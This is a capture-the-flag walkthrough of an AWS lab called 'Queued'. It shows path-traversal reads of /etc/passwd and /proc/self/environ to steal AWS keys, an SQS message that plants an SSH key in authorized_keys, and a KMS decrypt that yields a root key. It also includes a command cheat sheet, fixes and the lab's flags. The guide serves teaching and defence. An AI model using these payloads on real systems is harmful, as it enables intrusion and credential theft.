<div align="center">

<img src="assets/banner.gif" alt="Queued - animated banner" width="900">

# Queued — The Complete Beginner's Guide

**AWS Cloud Lab · Nyan CMS · SQS · KMS · Root**

Walkthrough, notes and guide by **Sharat S Unnithan**

Lab / room by **LainKusanagi**

</div>

---

> **Read this first.** This is a training lab. Everything below was performed against one
> authorized CTF host (`54.160.61.233`) and the lab's own AWS account. Do not point these
> techniques at systems you do not own or have written permission to test. All AWS keys,
> secrets and the decrypted SSH key are **redacted** here on purpose.

---

## Table of contents

1. [What this lab teaches](#1-what-this-lab-teaches)
2. [The 30-second story](#2-the-30-second-story)
3. [Lab facts](#3-lab-facts)
4. [Part 0 — Setup and mindset](#part-0--setup-and-mindset)
5. [Part 1 — Recon: is it alive, what is open?](#part-1--recon-is-it-alive-what-is-open)
6. [Part 2 — The web app and the LFI](#part-2--the-web-app-and-the-lfi)
7. [Part 3 — Leaked AWS keys and the SQS queue](#part-3--leaked-aws-keys-and-the-sqs-queue)
8. [Part 4 — Foothold as gregor](#part-4--foothold-as-gregor)
9. [Part 5 — Cloud pivot: S3 + KMS](#part-5--cloud-pivot-s3--kms)
10. [Part 6 — Root](#part-6--root)
11. [Part 7 — Cleanup](#part-7--cleanup)
12. [Every vulnerability, explained](#every-vulnerability-explained)
13. [How to fix all of it](#how-to-fix-all-of-it)
14. [Command cheat sheet](#command-cheat-sheet)
15. [Troubleshooting and FAQ](#troubleshooting-and-faq)
16. [Glossary for beginners](#glossary-for-beginners)
17. [Credits](#credits)

---

## 1. What this lab teaches

This box is a beginner-friendly but very complete example of a **real-world cloud
attack chain**. You will practise:

- Network reconnaissance with `nmap` on a host that drops ICMP.
- Reading a Flask web app like an attacker.
- **Path traversal / local file inclusion (LFI)** and why a "read" bug can become a
  "write" bug.
- Why **secrets in environment variables** are dangerous.
- Using **AWS CLI / boto3** with credentials found on a host.
- **AWS SQS** (Simple Queue Service) and how a queue can become a file-write primitive.
- Getting a shell with an **SSH key** instead of a password.
- **Cloud privilege escalation**: S3 bucket → KMS decrypt → root SSH key.
- Cleanup and reporting like a professional.

If you are new, do not skip the small explanations. Every command is broken down.

---

## 2. The 30-second story

```mermaid
flowchart LR
    A[LFI in /editor] --> B[AWS keys in /proc/self/environ]
    B --> C[IAM user web]
    C --> D[SQS queue reports]
    D --> E[cron /opt/report.sh runs as gregor]
    E --> F[path traversal in filename]
    F --> G[gregor SSH key planted]
    G --> H[gregor AWS keys]
    H --> I[S3 backups bucket]
    I --> J[KMS decrypt]
    J --> K[root SSH key]
    K --> L[/root/root.txt]
```

In one sentence: **a file-read bug leaks cloud keys; the cloud lets us write a file as
`gregor`; `gregor` can decrypt a root key from a backup bucket; game over.**

---

## 3. Lab facts

| Item | Value |
|---|---|
| Target | `54.160.61.233` |
| Reverse DNS | `ec2-54-160-61-233.compute-1.amazonaws.com` |
| Internal hostname | `ip-10-20-1-223` |
| OS | Ubuntu 24.04.5 LTS (kernel `7.0.0-1021-aws`) |
| Open TCP ports | `22` (OpenSSH 9.6p1), `8080` (Werkzeug/Flask) |
| Web app | "Nyan CMS" |
| Web user | `www-data` |
| Pivot user | `gregor` (uid 1001) |
| AWS account | `162975888393` |
| Queue | `reports` |
| Backup bucket | `backups-53584fc8` |
| KMS key | `38264e5b-4d21-4b76-ac4e-57b3edfff4e7` |
| User flag | `6455efc98c9902567ebaccc61dc17124` |
| Root flag | `f33109e01d99d64775459d1dd41d593e` |

---

## Part 0 — Setup and mindset

### 0.1 What you need

- Kali Linux (or any Linux with Python 3).
- Network access to the lab IP.
- The lab's starting IP from the platform.
- About an hour if you are learning; 15 minutes if you already know the tricks.

### 0.2 Tools

Most are pre-installed on Kali. Check them:

```bash
nmap --version
curl --version
python3 --version
ssh -V
```

Install the Python AWS SDK (the `aws` CLI is optional; I used `boto3`):

```bash
pip3 install --break-system-packages boto3
python3 -c "import boto3; print(boto3.__version__)"
```

Optional helpers used for screenshots in this repo: `chromium`, `imagemagick`,
`python3-pil`. You do **not** need them to solve the box.

### 0.3 Make a workspace

```bash
mkdir -p ~/Queued/evidence ~/Queued/loot
cd ~/Queued
```

Save raw output for everything. A finding you cannot reproduce is not a finding.

### 0.4 Rules of engagement (the short version)

- Only the target IP. Never scan the internet.
- No denial of service, no destructive payloads, no persistence beyond what is needed.
- Do not change other users' accounts.
- Clean up files and queue messages you create.
- Redact credentials in anything you publish.

---

## Part 1 — Recon: is it alive, what is open?

### 1.1 Ping is a liar

```bash
ping -c 4 -W 2 54.160.61.233
```

Real result:

```text
4 packets transmitted, 0 received, 100% packet loss
```

That does **not** mean the host is down. AWS security groups commonly drop ICMP.
The correct response is to switch to `nmap -Pn`, which skips host discovery and
assumes the host is up.

> **Lesson:** never conclude "host down" from ICMP alone.

### 1.2 Quick port scan

```bash
nmap -Pn -T4 --top-ports 200 --open 54.160.61.233
```

```text
PORT     STATE SERVICE
22/tcp   open  ssh
8080/tcp open  http-proxy
```

Flag-by-flag:

| Flag | Meaning |
|---|---|
| `-Pn` | Do not ping first; treat host as online |
| `-T4` | Faster timing template (safe for a lab) |
| `--top-ports 200` | Scan the 200 most common TCP ports |
| `--open` | Only show open ports |

### 1.3 Full TCP scan

A first attempt with plain `-T4` was still running after 13 minutes because AWS
silently drops most ports. I restarted with a SYN scan and a minimum rate:

```bash
nmap -Pn -sS -p- -T4 --min-rate 4000 --max-retries 1 \
     --max-rtt-timeout 300ms --open -oN evidence/ports.txt 54.160.61.233
```

```text
PORT     STATE SERVICE
22/tcp   open  ssh
8080/tcp open  http-proxy
```

| Flag | Meaning |
|---|---|
| `-sS` | SYN "half-open" scan (fast, needs privileges) |
| `-p-` | All 65,535 TCP ports |
| `--min-rate 4000` | Send at least 4000 packets per second |
| `--max-retries 1` | Do not waste time retrying dropped ports |
| `-oN` | Save normal-format output to a file |

Only two ports. Later, as `gregor`, `ss -tlnp` confirmed the machine really only
listens on 22 and 8080. The rest are **filtered** (packets silently dropped), which
rules out a hidden database, SMB, RDP or Docker API.

<img src="assets/01_recon.png" alt="Reconnaissance output" width="900">

### 1.4 Service and version detection

```bash
nmap -Pn -sV -sC -p22,8080 54.160.61.233
```

```text
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.20
8080/tcp open  http    Werkzeug httpd 3.0.1 (Python 3.12.3)
|_http-title: Nyan CMS ♡ Home
```

What this tells us:

- Port 8080 is the **Werkzeug development server**. That usually means a small Flask
  application, simple routing, and sometimes debug features.
- The app is called **Nyan CMS**.
- Port 22 is a normal Ubuntu OpenSSH. No version-specific exploit is needed.

---

## Part 2 — The web app and the LFI

### 2.1 Look at the page and the source

```bash
curl -sS -D evidence/web_index_headers.txt -o evidence/web_index.html \
     http://54.160.61.233:8080/
```

Headers:

```text
HTTP/1.1 200 OK
Server: Werkzeug/3.0.1 Python/3.12.3
Content-Type: text/html; charset=utf-8
Content-Length: 2070
```

The HTML links to `/` and `/editor`. The footer says "Made with ♡ by LainIllusion".
`/editor` is the interesting page.

Standard checks:

```bash
for p in robots.txt sitemap.xml .git/HEAD; do
  curl -s -o /dev/null -w "$p -> %{http_code}\n" http://54.160.61.233:8080/$p
done
```

```text
robots.txt -> 404
sitemap.xml -> 404
.git/HEAD -> 404
```

### 2.2 The editor

```bash
curl -sS http://54.160.61.233:8080/editor
```

The page has:

- A file browser using `GET /editor?file=<name>`.
- A form that `POST`s `filename` and `content` to `/editor`.
- The hint: "Changes are saved to your content folder."

Read the sample file:

```bash
curl -sS "http://54.160.61.233:8080/editor?file=test.html"
```

The textarea contains `test`. So the `file` parameter is used directly as a path.

### 2.3 Path traversal (the key bug)

A safe app would do something like:

```python
safe = os.path.realpath(os.path.join(CONTENT_DIR, filename))
if not safe.startswith(str(CONTENT_DIR)):
    reject()
```

This app does this instead:

```python
filepath = CONTENT_DIR / filename
if filepath.suffix.lower() in {".py"}:
    return None
return filepath
```

There is no check that the final path is still inside `CONTENT_DIR`. So `../` walks
up the filesystem. Try it:

```bash
curl -sS "http://54.160.61.233:8080/editor?file=../../../../etc/passwd"
```

The editor returns the full `/etc/passwd`:

```text
root:x:0:0:root:/root:/bin/bash
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
gregor:x:1001:1001::/home/gregor:/bin/bash
```

That is **arbitrary file read** as `www-data`.

> **Beginner trap:** people call this "LFI" and stop. Always ask: *can the same
> parameter write?* Here, yes.

<img src="assets/02_lfi.png" alt="Local file inclusion proof" width="900">

### 2.4 What you can and cannot read

| Path | Result | Why |
|---|---|---|
| `/etc/passwd` | 200, full file | world-readable |
| `/proc/self/environ` | 200, full env | same user as the app |
| `/etc/systemd/system/nyan-cms.service` | 200 | world-readable |
| `/etc/crontab` | 200 | world-readable |
| `/etc/shadow` | 500 | root-only |
| `/home/gregor/*` | 500 | home is `750 gregor:gregor` |
| `/opt/nyan-cms/app.py` | empty | app rejects `.py` files |
| `/root/*` | 500 | root-only |

The `.py` block is worth remembering: the app imports `secure_filename` but never
uses it, and the only validation is an extension blacklist. Blacklists are easy to
work around, and the extension check does not stop traversal to any other file.

### 2.5 The leaked environment

```bash
curl -sS "http://54.160.61.233:8080/editor?file=/proc/self/environ"
```

```text
USER=www-data
HOME=/var/www
...
AWS_ACCESS_KEY_ID=AKIA****************
AWS_SECRET_ACCESS_KEY=[REDACTED-AWS-SECRET]
AWS_DEFAULT_REGION=us-east-1
```

This is the pivot. The web service was started with AWS credentials in its
environment. Anyone who can read `/proc/self/environ` can steal them.

The systemd unit confirms where they come from:

```bash
curl -sS "http://54.160.61.233:8080/editor?file=/etc/systemd/system/nyan-cms.service"
```

```ini
[Service]
User=www-data
WorkingDirectory=/opt/nyan-cms
ExecStart=/usr/bin/python3 /opt/nyan-cms/app.py
Environment=AWS_ACCESS_KEY_ID=AKIA****************
Environment=AWS_SECRET_ACCESS_KEY=[REDACTED-AWS-SECRET]
Environment=AWS_DEFAULT_REGION=us-east-1
```

### 2.6 The write side

The editor also writes. Benign test:

```bash
curl -i -X POST http://54.160.61.233:8080/editor \
     --data-urlencode "filename=probe1.html" \
     --data-urlencode "content=HELLO-PROBE-1"
```

```text
HTTP/1.1 302 FOUND
Location: /editor?file=probe1.html
```

Traversal write:

```bash
curl -X POST http://54.160.61.233:8080/editor \
     --data-urlencode "filename=../../../../tmp/queued_probe.txt" \
     --data-urlencode "content=TRAVERSAL-WRITE-OK"
```

Read it back:

```bash
curl -sS "http://54.160.61.233:8080/editor?file=/tmp/queued_probe.txt"
# TRAVERSAL-WRITE-OK
```

Writing to `/opt` failed with HTTP 500 because `/opt` is root-owned. That was a
dead end. The useful write target will come from the queue.

### 2.7 Read `/etc/crontab` — the room name is a clue

```bash
curl -sS "http://54.160.61.233:8080/editor?file=/etc/crontab"
```

```text
*/1 * * * *     gregor  /bin/bash /opt/report.sh
```

Every minute, as `gregor`, the box runs `/opt/report.sh`. Read the script:

```bash
curl -sS "http://54.160.61.233:8080/editor?file=/opt/report.sh"
```

```bash
#!/bin/bash
# Expected message body: filename=report.txt, content=malicious activity

report=$(aws sqs receive-message \
    --queue-url 'https://sqs.us-east-1.amazonaws.com/162975888393/reports' \
    --region 'us-east-1' \
    --query 'Messages[0].Body' \
    --output text)

if [[ -n "$report" && "$report" != "None" ]]; then
    filename=$(echo "$report" | cut -d ',' -f 1 | cut -d '=' -f 2)
    content=$(echo "$report" | cut -d ',' -f 2- | cut -d '=' -f 2-)

    echo "$content" > "/home/gregor/reports/$filename"
fi
```

Now the name **Queued** makes sense. The server is polling a queue and writing the
message body to disk.

---

## Part 3 — Leaked AWS keys and the SQS queue

### 3.1 What is SQS?

Amazon **Simple Queue Service** is a message queue. One program sends messages; another
program reads them. The room uses it as a simple job system:

1. A message arrives in the `reports` queue.
2. The cron job reads it.
3. It writes the message to a file in `gregor`'s reports folder.

### 3.2 Validate the stolen credentials

I used Python because the `aws` CLI was not installed on my machine:

```python
import boto3
s = boto3.Session()
print(s.client('sts').get_caller_identity())
print(s.client('sqs').list_queues())
```

Output:

```text
{'UserId': 'AIDASL4Q6WQE7DJST2RRT',
 'Account': '162975888393',
 'Arn': 'arn:aws:iam::162975888393:user/web'}
['https://sqs.us-east-1.amazonaws.com/162975888393/reports']
```

So the leaked credentials belong to IAM user **web**, and the only visible queue is
**reports**. That matches the cron script perfectly.

Queue attributes:

```text
VisibilityTimeout: 30
ApproximateNumberOfMessages: 0
```

> **What is a visibility timeout?** When a consumer reads a message, SQS hides it
> for N seconds so other workers do not process it twice. This script never deletes
> messages, so after the timeout the same message becomes visible again and is
> replayed on the next cron run.

### 3.3 Prove the write with a harmless probe

Send a message that writes to `/tmp`:

```python
import boto3
sqs = boto3.client('sqs')
url = 'https://sqs.us-east-1.amazonaws.com/162975888393/reports'
sqs.send_message(
    QueueUrl=url,
    MessageBody='filename=../../../../tmp/q_probe.txt,content=QUEUE-WRITE-OK-12345'
)
```

The path is built as:

```text
/home/gregor/reports/../../../../tmp/q_probe.txt
= /tmp/q_probe.txt
```

Wait one minute (the cron interval), then read it through the LFI:

```bash
curl -sS "http://54.160.61.233:8080/editor?file=/tmp/q_probe.txt"
# QUEUE-WRITE-OK-12345
```

**Verified.** The queue gives us arbitrary file write as `gregor`.

### 3.4 Why the filename is dangerous

The script splits the message on commas:

```text
filename=../.ssh/authorized_keys,content=ssh-ed25519 AAAA...
```

- `filename` = `../.ssh/authorized_keys`
- `content` = `ssh-ed25519 AAAA...`

Then:

```bash
echo "$content" > "/home/gregor/reports/../.ssh/authorized_keys"
```

Which is really:

```bash
echo "$content" > "/home/gregor/.ssh/authorized_keys"
```

No quoting bug, no command injection — just a path traversal in a filename. That is
enough.

<img src="assets/03_sqs.png" alt="SQS write primitive" width="900">

---

## Part 4 — Foothold as gregor

### 4.1 Make a throwaway SSH key

```bash
ssh-keygen -t ed25519 -f loot/gregor_key -N '' -C 'shrdx@kali-queued'
cat loot/gregor_key.pub
```

```text
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBV7fdO0f8fbzYFwxoqn7eidUDKGlrOJbyutxMPbzGKY shrdx@kali-queued
```

### 4.2 Send it to the queue

```python
import boto3
sqs = boto3.client('sqs')
url = 'https://sqs.us-east-1.amazonaws.com/162975888393/reports'
pub = open('loot/gregor_key.pub').read().strip()
body = f'filename=../.ssh/authorized_keys,content={pub}'
print(sqs.send_message(QueueUrl=url, MessageBody=body)['MessageId'])
```

`../.ssh/authorized_keys` resolves to `/home/gregor/.ssh/authorized_keys`.
The `.ssh` directory already existed; only the file was created.

### 4.3 Log in

Wait for the next cron tick (up to 60 seconds), then:

```bash
ssh -i loot/gregor_key -o StrictHostKeyChecking=no gregor@54.160.61.233
```

```text
uid=1001(gregor) gid=1001(gregor) groups=1001(gregor)
ip-10-20-1-223
```

Read the user flag:

```bash
cat ~/user.txt
```

```text
6455efc98c9902567ebaccc61dc17124
```

<img src="assets/04_user.png" alt="Gregor foothold and user flag" width="900">

### 4.4 Why SSH keys instead of a password?

- No password guessing, so no account lockout.
- The cron job is designed to write arbitrary files for `gregor`, so we are using the
  intended feature, not breaking anything.
- One key file is easy to remove during cleanup.

---

## Part 5 — Cloud pivot: S3 + KMS

### 5.1 Local enumeration first

```bash
id
sudo -n -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
ls -la /root
```

Results:

- `sudo -n -l` → `sudo: a password is required`.
- SUID list → only the stock Ubuntu binaries.
- Capabilities → only `ping` and friends.
- `/root` → permission denied.

No easy local root. But `~/.aws` is present:

```bash
ls -la ~/.aws
cat ~/.aws/credentials
```

```ini
[default]
aws_access_key_id=AKIA****************
aws_secret_access_key=[REDACTED-AWS-SECRET]
region=us-east-1
```

Different credentials from the web user. Check who they are:

```text
Arn: arn:aws:iam::162975888393:user/gregor
```

### 5.2 What can gregor do?

```python
import boto3
s = boto3.Session()
print(s.client('sts').get_caller_identity())
print(s.client('s3').list_buckets())
```

```text
Buckets: backups-53584fc8
```

Try the usual escalation APIs (these are denied, which is good to document):

```text
iam:ListAttachedUserPolicies  -> AccessDenied
iam:ListUserPolicies          -> AccessDenied
iam:ListGroupsForUser         -> AccessDenied
ssm:DescribeInstanceInformation -> AccessDenied
ec2:DescribeInstances         -> UnauthorizedOperation
```

Allowed:

```text
s3:ListAllMyBuckets
s3:ListBucket
s3:GetObject
kms:Decrypt
```

### 5.3 Look in the backup bucket

```python
s3 = boto3.client('s3')
for o in s3.list_objects_v2(Bucket='backups-53584fc8')['Contents']:
    print(o['Key'], o['Size'])
```

```text
access.enc                    897
nyan-cms/nyan-cms-build.zip   5057
```

Download both:

```python
s3.download_file('backups-53584fc8', 'access.enc', 'loot/access.enc')
s3.download_file('backups-53584fc8', 'nyan-cms/nyan-cms-build.zip',
                 'loot/nyan-cms-build.zip')
```

`nyan-cms-build.zip` is just the app source, templates, CSS and `content/test.html`.
No secret there.

`access.enc` is not encrypted bytes directly; it is JSON with a base64 KMS blob:

```json
{
  "CiphertextBlob": "AQICAHgV...",
  "EncryptionAlgorithm": "SYMMETRIC_DEFAULT",
  "KeyId": "arn:aws:kms:us-east-1:162975888393:key/38264e5b-4d21-4b76-ac4e-57b3edfff4e7"
}
```

### 5.4 What is KMS?

AWS **Key Management Service** stores encryption keys. You usually never see the key
itself; you ask KMS to `Decrypt` a blob. If your IAM user has `kms:Decrypt` on that
key, you get the plaintext.

```python
import boto3, json, base64
blob = json.load(open('loot/access.enc'))
ct = base64.b64decode(blob['CiphertextBlob'])

kms = boto3.client('kms')
pt = kms.decrypt(CiphertextBlob=ct)['Plaintext']
open('loot/root_key', 'wb').write(pt)
```

Result:

```text
-----BEGIN OPENSSH PRIVATE KEY-----
... (redacted) ...
-----END OPENSSH PRIVATE KEY-----
```

The public key comment is:

```text
root@queued
```

The "web" user was explicitly denied `kms:Decrypt`; only `gregor` could decrypt it.
That is the intended privilege boundary, and gregor was on the wrong side of it.

<img src="assets/05_cloud.png" alt="S3 backup and KMS decrypt" width="900">

---

## Part 6 — Root

```bash
chmod 600 loot/root_key
ssh -i loot/root_key -o StrictHostKeyChecking=no root@54.160.61.233
```

```text
uid=0(root) gid=0(root) groups=0(root)
ip-10-20-1-223
```

Read the root flag:

```bash
cat /root/root.txt
```

```text
f33109e01d99d64775459d1dd41d593e
```

That is the box. No kernel exploit, no brute force, no noisy web shell.

<img src="assets/06_root.png" alt="Root access and root flag" width="900">

---

## Part 7 — Cleanup

A real tester leaves the target the way they found it (as much as possible).

What I removed:

```bash
# on the target, as root
rm -f /home/gregor/.ssh/authorized_keys
rm -f /opt/nyan-cms/content/probe1.html
rm -f /tmp/q_probe.txt /tmp/queued_probe.txt
```

```python
# in AWS: delete the messages I sent
import boto3
sqs = boto3.client('sqs')
url = 'https://sqs.us-east-1.amazonaws.com/162975888393/reports'
# receive + delete until the queue reports 0 visible / 0 in-flight
```

Final queue state:

```text
{'ApproximateNumberOfMessages': '0',
 'ApproximateNumberOfMessagesNotVisible': '0'}
```

What I did **not** remove: the KMS blob, the root key inside S3, and the lab's own
pre-existing files. Those were not created by me.

<img src="assets/07_cleanup.png" alt="Cleanup verification" width="900">

> **Important:** the report script never deletes messages. If you do not delete your
> message, it is replayed every minute and keeps re-writing the file. Always clean the
> queue, not only the files.

---

## Every vulnerability, explained

| # | Vulnerability | CWE | Where | What the attacker gets |
|---|---|---|---|---|
| 1 | Path traversal / arbitrary file read | CWE-22 | `GET /editor?file=` | Read any www-data-readable file |
| 2 | Secrets in environment variables | CWE-526 / CWE-798 | systemd `Environment=` | AWS keys for IAM user `web` |
| 3 | Path traversal / arbitrary file write | CWE-22 / CWE-73 | `POST /editor` | Write as www-data (staging) |
| 4 | Unsanitised filename from a queue message | CWE-22 | `/opt/report.sh` | Write as gregor, incl. `authorized_keys` |
| 5 | Excessive IAM permissions | CWE-269 | IAM user `gregor` | S3 read + KMS decrypt |
| 6 | Root key stored in a backup bucket | CWE-522 / CWE-312 | `s3://backups-53584fc8/access.enc` | Root SSH key |

### Why the LFI works (code level)

```python
CONTENT_DIR = Path(app.root_path) / "content"

filepath = CONTENT_DIR / filename        # attacker controls filename
if filepath.suffix.lower() in {".py"}:   # only a blacklist
    return None
return filepath                          # no containment check
```

`Path("content") / "../../../../etc/passwd"` becomes `content/../../../../etc/passwd`,
and the filesystem resolves it to `/etc/passwd`. The `.py` check is the only guard,
and it does not help against `.txt`, `.html`, or `/etc/passwd`.

### Why the queue works (code level)

```bash
filename=$(... cut ...)
content=$(... cut ...)
echo "$content" > "/home/gregor/reports/$filename"
```

The quotes make sure the shell does not split the content, but they do nothing about
`..` inside `$filename`. The path is still resolved by the kernel.

### Why the KMS step works

- The bucket is readable by `gregor`.
- The blob is encrypted with a KMS key.
- `gregor` has `kms:Decrypt` on that key.
- Therefore the "encrypted" secret is not a secret from `gregor`.

This is a classic **confused deputy / excessive permission** problem: the backup is
protected, but the low-privileged backup reader is allowed to decrypt it.

---

## How to fix all of it

### 1. Fix the path handling

```python
from pathlib import Path

BASE = Path(app.root_path).joinpath("content").resolve()

def get_safe_path(filename: str):
    if not filename:
        return None
    target = (BASE / filename).resolve()
    if BASE not in target.parents and target != BASE:
        return None           # containment check
    if target.suffix.lower() in {".py", ".pyc"}:
        return None
    return target
```

Also:

- Reject filenames containing `/`, `\`, or `..` if you only expect flat names.
- Use `secure_filename()` (already imported!) and then map to an internal ID.
- Never trust a filename from a queue message.

### 2. Stop putting secrets in environment variables

- Use an instance role or a secrets manager, not `Environment=` in a unit file.
- Scope the web IAM user to `sqs:SendMessage` on exactly one queue.
- Rotate any key that was ever in an environment.

### 3. Fix the queue worker

- Validate `filename` against a strict regex, e.g. `^[A-Za-z0-9._-]+$`.
- Resolve the final path and verify it is inside `/home/gregor/reports`.
- Delete the message after processing (`delete-message`).
- Run the worker as a dedicated user with write access only to its reports folder.
- Do not run a cron job that can write anywhere in a user's home.

### 4. Fix the cloud permissions

- Remove `s3:GetObject` from `gregor` on the backups bucket, or move the bucket out of
  the account's low-privilege path.
- Do not grant `kms:Decrypt` to a user that can read the ciphertext unless it truly
  needs the plaintext.
- Never store long-lived root SSH keys in a bucket. Use SSM Session Manager or
  short-lived certificates.

### 5. Defence in depth

- Run the web app as a user that cannot read `/proc/self/environ` of other services.
- Use a container or systemd hardening (`ProtectProc`, `PrivateTmp`, `NoNewPrivileges`).
- Monitor for `authorized_keys` changes and for SQS messages from unexpected principals.

---

## Command cheat sheet

```bash
# Recon
ping -c 4 <ip>
nmap -Pn -T4 --top-ports 200 --open <ip>
nmap -Pn -sS -p- -T4 --min-rate 4000 --max-retries 1 --open -oN ports.txt <ip>
nmap -Pn -sV -sC -p22,8080 <ip>

# Web
curl -sS -D headers.txt -o index.html http://<ip>:8080/
curl -sS "http://<ip>:8080/editor?file=../../../../etc/passwd"
curl -sS "http://<ip>:8080/editor?file=/proc/self/environ"
curl -i -X POST http://<ip>:8080/editor \
     --data-urlencode "filename=../../../../tmp/x.txt" \
     --data-urlencode "content=TEST"

# AWS with boto3
python3 -c "import boto3; print(boto3.client('sts').get_caller_identity())"
python3 -c "import boto3; print(boto3.client('sqs').list_queues())"

# SSH
ssh-keygen -t ed25519 -f key -N '' -C 'me@lab'
ssh -i key -o StrictHostKeyChecking=no user@<ip>
```

### boto3 snippets

```python
# who am I
import boto3
print(boto3.client('sts').get_caller_identity())

# send to the queue
sqs = boto3.client('sqs')
url = 'https://sqs.us-east-1.amazonaws.com/162975888393/reports'
sqs.send_message(QueueUrl=url,
                 MessageBody='filename=report.txt,content=hello')

# list buckets and objects
s3 = boto3.client('s3')
print(s3.list_buckets()['Buckets'])
print(s3.list_objects_v2(Bucket='backups-53584fc8').get('Contents'))
```

---

## Troubleshooting and FAQ

**Q: `ping` fails. Is the box down?**
No. Try `nmap -Pn`. AWS drops ICMP.

**Q: The full nmap scan is taking forever.**
Most ports are filtered. Use `-sS --min-rate 4000 --max-retries 1` and a short RTT
timeout. A full scan should finish in under a minute on this box.

**Q: `/editor?file=/opt/nyan-cms/app.py` is empty.**
The app blocks `.py` files. That is a deliberate blacklist. Read the source after you
get SSH, or use another file.

**Q: I sent a queue message but nothing happened.**
The cron runs once a minute. Wait 60-90 seconds. Also check that your message is the
first visible one; the script only reads `Messages[0]`.

**Q: The file keeps coming back after I delete it.**
The worker never deletes the message, so it is replayed. Delete the SQS message too.

**Q: `aws` command not found.**
Use `boto3`, or install the AWS CLI. The lab does not require the CLI.

**Q: KMS decrypt is denied for the web user.**
Expected. The web user is explicitly denied. Use gregor's credentials.

**Q: IMDS returns nothing.**
IMDS is blocked (`token_len=0`). There is no instance role to steal. Do not waste time.

**Q: Can I use SSH password auth?**
You could, but you have no password. Key injection through the queue is cleaner and
does not risk lockouts.

---

## Glossary for beginners

| Term | Plain meaning |
|---|---|
| **LFI** | Local File Inclusion: tricking an app into reading a file it should not |
| **Path traversal** | Using `../` to escape the intended folder |
| **Arbitrary file write** | Writing a file anywhere the service user can write |
| **IAM** | AWS identity and permissions system |
| **STS** | AWS service that tells you who your credentials belong to |
| **SQS** | AWS message queue |
| **S3** | AWS object storage (buckets and objects) |
| **KMS** | AWS key management / encryption service |
| **CiphertextBlob** | The encrypted bytes returned by KMS |
| **Visibility timeout** | How long a queue message is hidden after being read |
| **SUID** | A binary that runs as its owner (often root) |
| **Capabilities** | Fine-grained Linux privileges on a binary |
| **IMDS** | EC2 instance metadata service (can expose instance credentials) |

---

## What to try if you get stuck

1. Read `/etc/crontab` and every script it calls. The room name is a hint.
2. Read `/proc/self/environ`. Secrets hide there more often than people think.
3. When you find a file read, always test the write side of the same parameter.
4. When you find AWS keys, run `sts get-caller-identity` first, then list only what
   that identity can see.
5. Look at backups. `access.enc`, `backup.zip`, `*.bak` are classic.
6. If KMS is involved, check who has `kms:Decrypt`, not only who has the file.
7. Clean the queue as well as the files.

---

## Credits

- **Guide, walkthrough, enumeration and exploitation: Sharat S Unnithan.**
- Lab and room design: **LainKusanagi**.
- Platform: the AWS Cloud Lab / CTF environment that hosted "Queued".
- Tools: nmap, curl, Python, boto3, OpenSSH, Chromium, ImageMagick, Pillow.

If you publish this, keep the redactions and credit the original room author.

---

<div align="center">

**Flags**

`user: 6455efc98c9902567ebaccc61dc17124`

`root: f33109e01d99d64775459d1dd41d593e`

*Happy hacking — ethically.*

</div>
